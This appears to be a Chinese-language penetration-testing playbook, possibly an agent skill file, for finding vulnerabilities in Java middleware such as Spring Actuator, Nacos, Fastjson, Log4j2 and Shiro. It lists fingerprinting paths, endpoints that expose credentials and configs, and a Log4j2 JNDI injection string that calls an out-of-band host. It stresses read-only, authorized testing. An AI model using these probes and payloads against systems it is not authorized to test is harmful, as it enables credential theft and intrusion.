---
name: java-middleware-hunting
title: Java 中间件与框架漏洞猎杀
description: Spring/Fastjson/Log4j/Shiro/Weblogic/Tomcat/Nacos/Actuator 等 Java 生态常见漏洞面的只读验证与实证路径。
tags: [java, spring, fastjson, log4j, shiro, nacos, actuator, weblogic]
---

# Java 中间件与框架漏洞猎杀手册

## 0. 原则
- 先指纹后验证：版本/组件仅作线索，必须拿到可利用实证（配置/凭据/回显/反连）。
- 优先只读或最小副作用验证；任何写操作/命令执行走审批护栏。

## 1. 快速指纹
- Header：`Server`、`X-Powered-By`、`X-Application-Context`、Set-Cookie（`JSESSIONID`、`rememberMe`）。
- 路径：`/actuator`、`/v3/api-docs`、`/swagger-ui.html`、`/nacos/`、`/druid/`、`/jolokia`、`/heapdump`、
  `/WEB-INF/web.xml`、`/favicon.ico`（Shiro 默认图标特征）。

## 2. 高价值面与验证
| 组件 | 验证点 | 实证标准 |
|---|---|---|
| Spring Actuator | `/actuator/env`、`/heapdump`、`/gateway/routes` | 读到 datasource 密码/密钥或 heapdump 内有凭据 |
| Nacos | `/nacos/v1/auth/users`、`/nacos/v1/cs/configs` 未授权 | 读到配置/用户列表 |
| Fastjson | 可解析 JSON 接口的 `@type` 探测（仅 OOB 验证） | OOB 回连命中（避免破坏性 gadget） |
| Log4j2 | `${jndi:ldap://OOB/...}` 注入 Header/参数 | OOB 命中 + 目标版本线索 |
| Shiro | `rememberMe=deleteMe` 特征，探测默认 key（授权靶场） | 登录态绕过或反序列化回连证据 |
| Druid | `/druid/index.html`、`/druid/sql.json` 未授权 | 可读 SQL/连接池配置 |
| Weblogic/Tomcat | CVE 路径探测（`/console/login`、`/manager/html`） | 未授权部署/会话/文件名回显 |
| Actuator Gateway | `/actuator/gateway/routes` 暴露 + SpEL 线索 | 请求头/响应头回显或 OOB |

## 3. 深度参考
- `references/spring-actuator-paths.md`：Actuator / Spring Boot 敏感路径与只读核验清单。
